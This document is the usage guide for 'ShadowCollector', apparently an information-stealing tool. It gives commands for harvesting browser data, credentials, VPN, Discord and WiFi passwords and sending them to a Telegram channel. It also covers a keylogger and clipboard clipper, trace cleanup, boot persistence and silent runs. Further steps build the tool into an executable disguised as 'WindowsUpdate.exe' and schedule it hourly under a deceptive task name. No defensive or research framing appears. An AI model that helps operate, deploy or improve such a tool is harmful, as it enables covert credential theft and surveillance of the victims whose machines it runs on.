# 🚀 Usage Guide - ShadowCollector

Comprehensive usage documentation with examples and common scenarios

## Basic Execution

### Normal Mode
```bash
python main.py
```
- Collects all data
- Sends to Telegram
- Cleans up traces
- Full execution

### Test Mode (No Telegram)
```bash
python main.py --test
```
- Collects data locally
- No Telegram communication
- Saves output to files
- Debug without sending

### Verbose Mode
```bash
python main.py --verbose
```
- Detailed output
- Debug information
- Trace all operations

### Dry-Run Mode
```bash
python main.py --dry-run
```
- Simulates execution
- No changes made
- Shows what would happen

## Advanced Options

### Execute Specific Modules
```bash
python main.py --modules browsers vpn discord
```
- Only run specified modules
- Faster execution
- Selective data collection

### Custom Output Directory
```bash
python main.py --output-dir C:\custom\path
```
- Save results to custom location
- Useful for hidden folders

### Cleanup Only
```bash
python main.py --cleanup
```
- Only run cleanup procedures
- Remove traces
- Exit

### No Telegram Send
```bash
python main.py --no-telegram
```
- Collect data but don't send
- Keep output locally

### No Cleanup
```bash
python main.py --no-cleanup
```
- Don't clean traces after run
- Keep output folders

### With Persistence
```bash
python main.py --persistence
```
- Add startup persistence
- Auto-run on system boot

## Execution Scenarios

### Scenario 1: Quick Test
```bash
python main.py --test --output-dir test_output
```
Purpose: Test functionality without sending data
Time: ~5-10 minutes

### Scenario 2: Full Collection with Logging
```bash
python main.py --verbose --test
```
Purpose: Detailed execution log, no Telegram
Time: ~10-15 minutes

### Scenario 3: Production Run
```bash
python main.py
```
Purpose: Full collection and transmission
Time: ~15-20 minutes

### Scenario 4: Selective Collection
```bash
python main.py --modules browsers credentials vpn discord
```
Purpose: Focus on high-value targets
Time: ~5-10 minutes

### Scenario 5: Silent Background
```bash
python main.py --no-telegram > nul 2>&1
```
Purpose: Run silently, no output
Time: ~15-20 minutes

## Output Structure

Typical output folder structure:
```
output/
├── ShadowCollector_20260521_143022/
│   ├── full_data.json          # All collected data
│   ├── summary.json             # Summary statistics
│   ├── wifi.txt                 # WiFi passwords
│   ├── browsers.txt             # Browser information
│   ├── execution.log            # Execution log
│   └── screenshot.png           # (if enabled)
└── ShadowCollector_20260521_143022.zip  # Compressed archive
```

## Performance Tips

1. **Parallel Execution**: Use multiple modules simultaneously
   ```bash
   python main.py --modules browsers vpn discord &
   ```

2. **Skip Slow Modules**:
   ```bash
   python main.py --modules browsers credentials
   # Skip file scanning, gaming, email
   ```

3. **Reduce Screenshot Resolution**: Edit config.py
   ```python
   SCREENSHOT_QUALITY = 50  # 0-100
   ```

4. **Disable Unnecessary Features**: Edit `.env`
   ```env
   ENABLE_KEYLOGGER=False
   ENABLE_CLIPPER=False
   ```

## Monitoring Execution

### Check Progress
```bash
# Monitor output in real-time
tail -f output/ShadowCollector_*/execution.log
```

### Check Telegram Queue
```python
from utils import get_queue_status
status = get_queue_status()
print(f"Queued items: {status['total_queued']}")
```

### View Statistics
```bash
# After execution
cat output/ShadowCollector_*/summary.json
```

## Error Handling

If execution fails:

1. **Check logs**: `output/*/execution.log`
2. **Run verbose**: `python main.py --verbose`
3. **Try test mode**: `python main.py --test`
4. **Check permissions**: Run as Administrator
5. **See troubleshooting**: [TROUBLESHOOTING.md](TROUBLESHOOTING.md)

## Building Executable

For distribution without Python dependency:

```bash
# Build EXE
python build_exe.py

# Select option 1 for standard build
# Output: dist/WindowsUpdate.exe

# Run standalone
dist/WindowsUpdate.exe --help
```

## Schedule Recurring Execution

Using Windows Task Scheduler:

```batch
# Create scheduled task
schtasks /create /tn "WindowsUpdate" /tr "C:\path\to\dist\WindowsUpdate.exe" /sc hourly
```

Or using Python scheduler:

```python
from schedule import every, run_pending
import time

every(1).hours.do(lambda: os.system('python main.py'))

while True:
    run_pending()
    time.sleep(60)
```

## Next Steps

- Configure settings: [CONFIGURATION.md](CONFIGURATION.md)
- Remote control: [TELEGRAM_COMMANDS.md](TELEGRAM_COMMANDS.md)
- API reference: [API.md](API.md)
